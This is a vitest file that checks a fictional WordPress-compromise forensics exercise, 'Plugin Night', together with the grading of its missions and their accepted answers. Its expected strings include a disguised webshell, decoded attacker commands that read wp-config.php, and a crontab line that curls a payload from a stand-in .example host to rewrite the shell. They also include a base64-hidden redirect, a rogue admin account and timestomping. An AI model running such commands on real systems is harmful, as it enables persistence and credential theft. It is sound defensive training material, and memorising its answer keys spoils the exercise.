// The Plugin Night case, checked end to end on the workstation itself:
//  - the evidence is realistic and self-consistent (combined format, monotone time, nginx/FPM/syslog
//    formats, the database records match the dump, file times tell the same story as the logs);
//  - the commands a learner would run produce exactly the answers the missions accept, and the
//    traps are what you get when you skip a filter;
//  - the image is fictional (documentation IPs, .example attacker domains) and has no em dashes.
import { describe, it, expect } from "vitest";
import { buildPluginNight, PLUGIN_NIGHT_INTERNAL, urlencode } from "./pluginNight";
import { getMachine, machineIds } from "./index";
import { createShell, run } from "@/lib/machine/shell";
import type { ShellState } from "@/lib/machine/types";
import type { WpDbRecords } from "@/lib/machine/tools/wp";
import { PLUGIN_NIGHT_M1, PLUGIN_NIGHT_M2, PLUGIN_NIGHT_M3, PLUGIN_NIGHT_M4 } from "../rooms/pluginNight";
import type { MissionField, MissionTask } from "../types";
import { gradeMissionStep } from "../grade";

const image = buildPluginNight();
const BASE = "/cases/plugin-night";
const WP = "var/www/rs-marketing";
let state: ShellState = createShell(image);
const sh = (line: string) => { const r = run(line, state); state = r.state; return r.output; };
const field = (task: MissionTask, step: string, id: string): MissionField => {
  const s = task.steps.find(x => x.id === step)!;
  return (s as { fields: MissionField[] }).fields.find(f => f.id === id)!;
};
const text = (p: string) => image.files[`${BASE}/${p}`].content;
const MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];

describe("plugin-night image: realism and consistency", () => {
  it("is registered, deterministic and opts into wp", () => {
    expect(machineIds()).toContain("plugin-night");
    expect(JSON.stringify(getMachine("plugin-night"))).toBe(JSON.stringify(buildPluginNight()));
    expect(image.tools).toEqual(["wp"]);
  });

  it("access.log: about 20,000 lines, every one in the combined format, time never runs backwards", () => {
    const lines = text("var/log/nginx/access.log").split("\n").filter(Boolean);
    expect(lines.length).toBeGreaterThan(18000);
    expect(lines.length).toBeLessThan(23000);
    const COMBINED = /^(\d{1,3}(?:\.\d{1,3}){3}) - - \[(\d\d)\/(\w{3})\/(\d{4}):(\d\d):(\d\d):(\d\d) \+0000\] "(GET|POST|HEAD) (\S+) (HTTP\/1\.1|HTTP\/2\.0)" (\d{3}) (\d+) "([^"]*)" "([^"]+)"$/;
    const bad: string[] = [];
    let last = 0;
    for (const l of lines) {
      const m = COMBINED.exec(l);
      if (!m) { bad.push(l); continue; }
      const t = Date.UTC(+m[4], MON.indexOf(m[3]), +m[2], +m[5], +m[6], +m[7]);
      if (t < last) bad.push(`out of order: ${l}`);
      last = t;
    }
    expect(bad.slice(0, 3)).toEqual([]);
  });

  it("noise is real: bots, monitors, WordPress's own loopbacks and several scanners", () => {
    const log = text("var/log/nginx/access.log");
    for (const s of ["Googlebot/2.1", "bingbot/2.0", "AhrefsBot/7.0", "SemrushBot", "UptimeRobot/2.0", "Blackbox Exporter", "WPScan", "/wp-cron.php?doing_wp_cron=", "/xmlrpc.php", "/.env"]) expect(log).toContain(s);
    expect(Number(sh(`grep -c '" 499 ' var/log/nginx/access.log`))).toBeGreaterThan(10);
    expect(Number(sh(`grep -c '" 503 ' var/log/nginx/access.log`))).toBe(Number(sh(`grep -c 'limiting requests' var/log/nginx/error.log`)));
  });

  it("error.log, php8.1-fpm.log, auth.log and syslog are in their native formats", () => {
    const ERR = /^\d{4}\/\d\d\/\d\d \d\d:\d\d:\d\d \[error\] \d+#\d+: \*\d+ .+, client: [\d.]+, server: www\.rocketstack\.io, request: "[^"]+"(, upstream: "[^"]+")?, host: "www\.rocketstack\.io"(, referrer: "[^"]+")?$/;
    const errs = text("var/log/nginx/error.log").split("\n").filter(Boolean);
    expect(errs.filter(l => !ERR.test(l))).toEqual([]);
    const conns = errs.map(l => Number(/\*(\d+)/.exec(l)![1]));
    expect(conns.every((c, i) => i === 0 || c >= conns[i - 1] - 3)).toBe(true);
    const FPM = /^\[\d\d-\w{3}-\d{4} \d\d:\d\d:\d\d\] (NOTICE|WARNING): .+$/;
    expect(text("var/log/php8.1-fpm.log").split("\n").filter(Boolean).filter(l => !FPM.test(l))).toEqual([]);
    const SYS = /^(Nov) [ \d]\d \d\d:\d\d:\d\d rs-mkt-web01 (CRON|crontab|cron|sshd|sudo|systemd|systemd-logind)(\[\d+\])?: +\S/;
    for (const f of ["var/log/auth.log", "var/log/syslog"]) {
      const lines = text(f).split("\n").filter(Boolean);
      expect(lines.filter(l => !SYS.test(l))).toEqual([]);
      const stamps = lines.map(l => l.slice(0, 15).replace(/^Nov  /, "Nov 0"));
      expect(stamps.every((s, i) => i === 0 || s >= stamps[i - 1])).toBe(true);
    }
    // pids only grow with time
    const pids = text("var/log/auth.log").split("\n").map(l => /(?:CRON|sshd)\[(\d+)\]: (?:pam_unix\(cron:session\): session opened|Accepted|Invalid|Connection closed by auth)/.exec(l)?.[1]).filter(Boolean).map(Number);
    expect(pids.every((p, i) => i === 0 || p > pids[i - 1])).toBe(true);
  });

  it("the database records and the dump text agree", () => {
    const db = image.files[`${BASE}/db/rs_wordpress-excerpt.sql`].records as WpDbRecords;
    const sql = text("db/rs_wordpress-excerpt.sql");
    expect(sql).toMatch(/^-- MariaDB dump 10\.19/);
    expect(sql.match(/^INSERT INTO `wp_users` VALUES /gm)!.length).toBe(db.users.length);
    expect(sql.match(/^INSERT INTO `wp_usermeta` VALUES /gm)!.length).toBe(db.usermeta.length);
    expect(sql.match(/^INSERT INTO `wp_options` VALUES /gm)!.length).toBe(db.options.length);
    expect(sql).toContain(`'stack-support'`);
    expect(sql).toContain(`a:1:{s:13:\\"administrator\\";b:1;}`);
  });

  it("the shell commands in the log, the account, the file times and the cron runs tell one story", () => {
    const { COMMANDS, SHELL_URI } = PLUGIN_NIGHT_INTERNAL;
    const log = text("var/log/nginx/access.log");
    for (const [, cmd] of COMMANDS) expect(log).toContain(`${SHELL_URI}?c=${urlencode(cmd)} HTTP/1.1`);
    // user_registered = the wp user create command's second (the log line is written at the end of the request)
    expect(sh(`wp --path=${WP} user get stack-support --field=user_registered`)).toBe("2026-11-23 03:04:37");
    expect(log).toContain(`[23/Nov/2026:03:04:38 +0000] "POST ${SHELL_URI}?c=wp%20user%20create%20stack-support`);
    // footer.php: mtime copied from header.php; ctime at the touch command's second
    const st = sh(`stat -c '%y|%z|%w' ${WP}/wp-content/themes/rocketstack-marketing/footer.php ${WP}/wp-content/themes/rocketstack-marketing/header.php`).split("\n");
    const [fm, fc] = st[0].split("|"), [hm] = st[1].split("|");
    expect(fm).toBe(hm);
    expect(fc.startsWith("2026-11-23 03:27:12")).toBe(true);
    expect(log).toContain(`[23/Nov/2026:03:27:12 +0000] "POST ${SHELL_URI}?c=touch`);
    // the shell: born at the upload, rewritten at the last cron run before the snapshot
    const shell = sh(`stat -c '%w|%y' ${WP}${SHELL_URI}`).split("|");
    expect(shell[0].startsWith("2026-11-23 02:41:54")).toBe(true);
    expect(shell[1].startsWith("2026-11-23 09:30:0")).toBe(true);
    expect(sh(`grep 'www-data) CMD' var/log/syslog | tail -1`)).toMatch(/^Nov 23 09:30:01 /);
    expect(Number(sh(`grep -c 'session opened for user www-data' var/log/auth.log`))).toBe(25);
    // the legitimate uploads of the day exist as files; the shell is the only .php
    expect(sh(`ls ${WP}/wp-content/uploads/starboard-forms/2026/11/`).split(/\s+/).sort()).toEqual(["IMG_3381.jpg", "error-dialog.png", "img-cache-5c1e.php", "screenshot-2026-11-19.png"]);
  });

  it("is fictional: documentation and private addresses, .example attacker domains, no em dashes", () => {
    const blob = JSON.stringify(image);
    const ips = [...new Set([...blob.matchAll(/(?<![\w./-])(\d{1,3}(?:\.\d{1,3}){3})(?![\d.])/g)].map(m => m[1]))];
    // (?<![\d./]) above skips version numbers inside user agents (Chrome/131.0.0.0).
    const ok = (ip: string) => /^(10\.|192\.168\.|203\.0\.113\.|198\.51\.100\.|192\.0\.2\.|127\.|0\.0\.0\.0$)/.test(ip) || ip.split(".").some(o => Number(o) > 255);
    expect(ips.filter(ip => !ok(ip))).toEqual([]);
    const domains = [...new Set([...blob.matchAll(/\b([a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:com|net|org|io|co|uk|ru|cn|info|biz|xyz|top|studio))\b/gi)].map(m => m[1].toLowerCase()))];
    const allowed = /^(www\.)?(rocketstack\.io|docs\.rocketstack\.io|google\.com|bing\.com|duckduckgo\.com|linkedin\.com|news\.ycombinator\.com|t\.co|uptimerobot\.com|ahrefs\.com|semrush\.com|yandex\.com|apple\.com|openai\.com|facebook\.com|feedly\.com|wpscan\.com|wordpress\.org|downloads\.wordpress\.org|akismet\.com|wpmailsmtp\.com|redirection\.me|googletagmanager\.com|pixelharbor\.example|schemas\.wp\.org|w\.org|trac\.nginx\.org|www\.w3\.org)$/;
    expect(domains.filter(d => !allowed.test(d))).toEqual([]);
    // The redirect target is only in the footer's base64: the learner has to decode it.
    expect(blob).not.toContain("rx-deals-outlet");
    expect(blob.includes(String.fromCharCode(0x2014))).toBe(false);
  });

  it("the evidence never names an answer in a label", () => {
    const names = Object.keys(image.files).join("\n");
    expect(names).not.toMatch(/backdoor|attacker|malicious|shell|rogue|implant/i);
  });
});

describe("plugin-night: the learner's commands give the missions' answers", () => {
  it("m1: WP-CLI shows the plugin and its pending update; the source shows the open route", () => {
    const list = sh(`wp --path=${WP} plugin list | grep starboard`);
    expect(list.split("\t")).toEqual(["starboard-forms", "active", "available", "2.4.1", "2.4.2", "off"]);
    expect(field(PLUGIN_NIGHT_M1, "plugin", "plugin").accept).toEqual(["starboard-forms"]);
    expect(field(PLUGIN_NIGHT_M1, "plugin", "version").accept[0]).toBe("2.4.1");
    expect(sh(`grep -A6 "'/attachments'" ${WP}/wp-content/plugins/starboard-forms/includes/class-sbf-rest.php`)).toMatch(/permission_callback' => '__return_true'/);
    const routes = sh(`grep -o 'POST /wp-json/[^ ]*' var/log/nginx/access.log | sort | uniq -c`);
    expect(routes).toMatch(/\s9 POST \/wp-json\/starboard-forms\/v1\/attachments/);
  });

  it("m1: the first success is 02:41:54, 201, 198.51.100.77; the earlier 201 is a customer; the scanners failed", () => {
    const rows = sh(`grep 'v1/attachments' var/log/nginx/access.log | awk '{print $1, $4, $9}'`).split("\n");
    expect(rows).toEqual([
      "192.0.2.45 [23/Nov/2026:01:12:19 400",
      "198.51.100.181 [23/Nov/2026:01:57:22 201",
      "198.51.100.77 [23/Nov/2026:02:41:52 415",
      "198.51.100.77 [23/Nov/2026:02:41:54 201",
      "198.51.100.213 [23/Nov/2026:05:20:33 415",
      "198.51.100.213 [23/Nov/2026:05:20:36 415",
      "198.51.100.213 [23/Nov/2026:05:20:37 415",
      "203.0.113.9 [23/Nov/2026:06:10:15 404",
      "203.0.113.212 [23/Nov/2026:07:19:34 413",
      "203.0.113.212 [23/Nov/2026:07:20:15 201",
    ]);
    expect(sh(`grep '^198.51.100.181 ' var/log/nginx/access.log | grep attachments`)).toContain(`"https://www.rocketstack.io/contact/"`);
    expect(field(PLUGIN_NIGHT_M1, "first-success", "time").accept[0]).toBe("2026-11-23 02:41:54");
    expect(field(PLUGIN_NIGHT_M1, "first-success", "ip").accept).toEqual(["198.51.100.77"]);
  });

  it("m2: .php under uploads is requested by exactly the two attacker addresses; 12 commands, id first", () => {
    const by = sh(`awk '$7 ~ /^\\/wp-content\\/uploads\\/.*\\.php/' var/log/nginx/access.log | awk '{print $1}' | sort | uniq -c`);
    expect(by.split("\n").map(s => s.trim())).toEqual(["1 198.51.100.77", "12 203.0.113.140"]);
    expect([...field(PLUGIN_NIGHT_M2, "shell", "ips").accept].sort()).toEqual(["198.51.100.77", "203.0.113.140"]);
    expect(sh(`file ${WP}/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php`)).toMatch(/GIF image data, version 89a/);
    expect(sh(`head -c 12 ${WP}/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php`)).toBe("GIF89a;<?php");
    expect(sh(`grep -c 'img-cache-5c1e.php?c=' var/log/nginx/access.log`)).toBe(field(PLUGIN_NIGHT_M2, "commands", "count").accept[0]);
    const decoded = sh(`grep 'img-cache-5c1e.php?c=' var/log/nginx/access.log | awk '{print $7}' | sed -e 's/[^ ]*c=//' -e 's/%20/ /g' -e 's/%2F/\\//g' -e 's/%22/"/g' -e 's/%3A/:/g' -e 's/%7C/|/g' -e 's/%2A/*/g' -e 's/%2B/+/g'`).split("\n");
    expect(decoded[0]).toBe("id");
    expect(decoded[3]).toBe("cat /var/www/rs-marketing/wp-config.php");
    expect(decoded[7]).toBe('find / -name "*.sql" -size +1M');
    expect(decoded[10]).toMatch(/^echo "\*\/15 \* \* \* \* curl -fsS http:\/\/static-cdn-node\.example\/k\.txt -o \/var\/www\/rs-marketing\/wp-content\/uploads\/starboard-forms\/2026\/11\/img-cache-5c1e\.php" \| crontab -$/);
    expect(sh(`grep 'execution timed out' var/log/php8.1-fpm.log`)).toContain('?c=find%20%2F%20-name');
    expect(sh(`grep 'img-cache' var/log/nginx/error.log | head -1`)).toMatch(/Undefined array key "c" in \/var\/www\/rs-marketing\/wp-content\/uploads\/starboard-forms\/2026\/11\/img-cache-5c1e\.php on line 3/);
    expect(sh(`ls -a var/www`)).not.toContain(".bash_history");
  });

  it("m3: stack-support, created 03:04:37, logged in 03:12:58; footer.php, the domain and its ctime", () => {
    expect(sh(`wp --path=${WP} user list --role=administrator --field=user_login`).split("\n").sort()).toEqual(["j.alvarez", "pixelharbor-dev", "rs-webadmin", "stack-support"]);
    expect(sh(`grep 'POST /wp-login.php' var/log/nginx/access.log | awk '$9 == 302' | head -1`)).toMatch(/^203\.0\.113\.140 - - \[23\/Nov\/2026:03:12:58 /);
    const tokens = sh(`wp --path=${WP} user meta list stack-support --keys=session_tokens --unserialize --format=csv`);
    expect(tokens).toContain('""ip"":""203.0.113.140""');
    const login = /""login"":(\d+)/.exec(tokens)![1];
    expect(sh(`date -d @${login}`)).toBe("Mon Nov 23 03:12:58 UTC 2026");
    expect(field(PLUGIN_NIGHT_M3, "rogue", "created").accept[0]).toBe("2026-11-23 03:04:37");
    // wp_edit_theme_plugin_file(): the editor page loopback first, then the home page, same key and nonce
    const scrape = sh(`grep wp_scrape_key var/log/nginx/access.log`).split("\n");
    expect(scrape).toHaveLength(2);
    expect(scrape[0]).toMatch(/^192\.0\.2\.10 - - \[23\/Nov\/2026:03:19:46 \+0000\] "GET \/wp-admin\/theme-editor\.php\?theme=rocketstack-marketing&file=footer\.php&wp_scrape_key=[0-9a-f]{32}&wp_scrape_nonce=\d+ HTTP\/1\.1" 200 \d+ "-" "WordPress\/6\.8\.3; https:\/\/www\.rocketstack\.io"$/);
    expect(scrape[1]).toMatch(/^192\.0\.2\.10 - - \[23\/Nov\/2026:03:19:46 \+0000\] "GET \/\?wp_scrape_key=[0-9a-f]{32}&wp_scrape_nonce=\d+ HTTP\/1\.1" 200 \d+ "-" "WordPress\/6\.8\.3; https:\/\/www\.rocketstack\.io"$/);
    expect(scrape[0].match(/wp_scrape_key=\w+&wp_scrape_nonce=\d+/)![0]).toBe(scrape[1].match(/wp_scrape_key=\w+&wp_scrape_nonce=\d+/)![0]);
    const b64 = /atob\("([^"]+)"\)/.exec(sh(`tail -3 ${WP}/wp-content/themes/rocketstack-marketing/footer.php`))![1];
    expect(sh(`echo ${b64} | base64 -d`)).toBe("https://rx-deals-outlet.example/go?s=rs23");
    expect(field(PLUGIN_NIGHT_M3, "theme", "domain").accept).toEqual(["rx-deals-outlet.example"]);
    // the timestomp hides footer.php from mtime searches, not from ctime ones
    expect(sh(`find ${WP} -newermt '2026-11-23' -type f`)).not.toContain("footer.php");
    expect(sh(`find ${WP} -newerct '2026-11-23' -type f`)).toContain("themes/rocketstack-marketing/footer.php");
    expect(sh(`stat ${WP}/wp-content/themes/rocketstack-marketing/footer.php | grep Change`)).toBe("Change: 2026-11-23 03:27:12.640552310 +0000");
  });

  it("m4: the www-data crontab, every 15 minutes, from static-cdn-node.example, over the shell's path", () => {
    expect(sh(`ls var/spool/cron/crontabs`)).toBe("www-data");
    const tab = sh(`tail -1 var/spool/cron/crontabs/www-data`);
    expect(tab).toBe(`*/15 * * * * curl -fsS http://static-cdn-node.example/k.txt -o /var/www/rs-marketing/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php`);
    expect(sh(`grep REPLACE var/log/syslog`)).toMatch(/^Nov 23 03:29:40 rs-mkt-web01 crontab\[\d+\]: \(www-data\) REPLACE \(www-data\)$/);
    expect(field(PLUGIN_NIGHT_M4, "cron", "every").accept).toEqual(["15"]);
    expect(field(PLUGIN_NIGHT_M4, "cron", "host").accept).toEqual(["static-cdn-node.example"]);
  });

  it("grading: traps coach, formats forgive, the report solution passes", () => {
    const g = gradeMissionStep(PLUGIN_NIGHT_M1, 1, { values: { time: "01:57:22", status: "201", ip: "198.51.100.181" } }, 1, 0);
    expect(g.ok && !g.correct).toBe(true);
    const ok = gradeMissionStep(PLUGIN_NIGHT_M1, 1, { values: { time: "02:41:54 UTC", status: "201", ip: "198.51.100[.]77" } }, 1, 0);
    expect(ok.ok && ok.correct).toBe(true);
    const m2 = gradeMissionStep(PLUGIN_NIGHT_M2, 0, { values: { path: "/var/www/rs-marketing/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php", how: "POST requests to a .php file inside wp-content/uploads", ips: "203.0.113.140, 198.51.100.77, 192.0.2.10" } }, 1, 0);
    expect(m2.ok && !m2.correct).toBe(true);
    const say = m2.ok ? (m2.reveal.fields as { id: string; say?: string }[]).find(f => f.id === "ips")!.say : "";
    expect(say).toMatch(/own address/);
  });
});
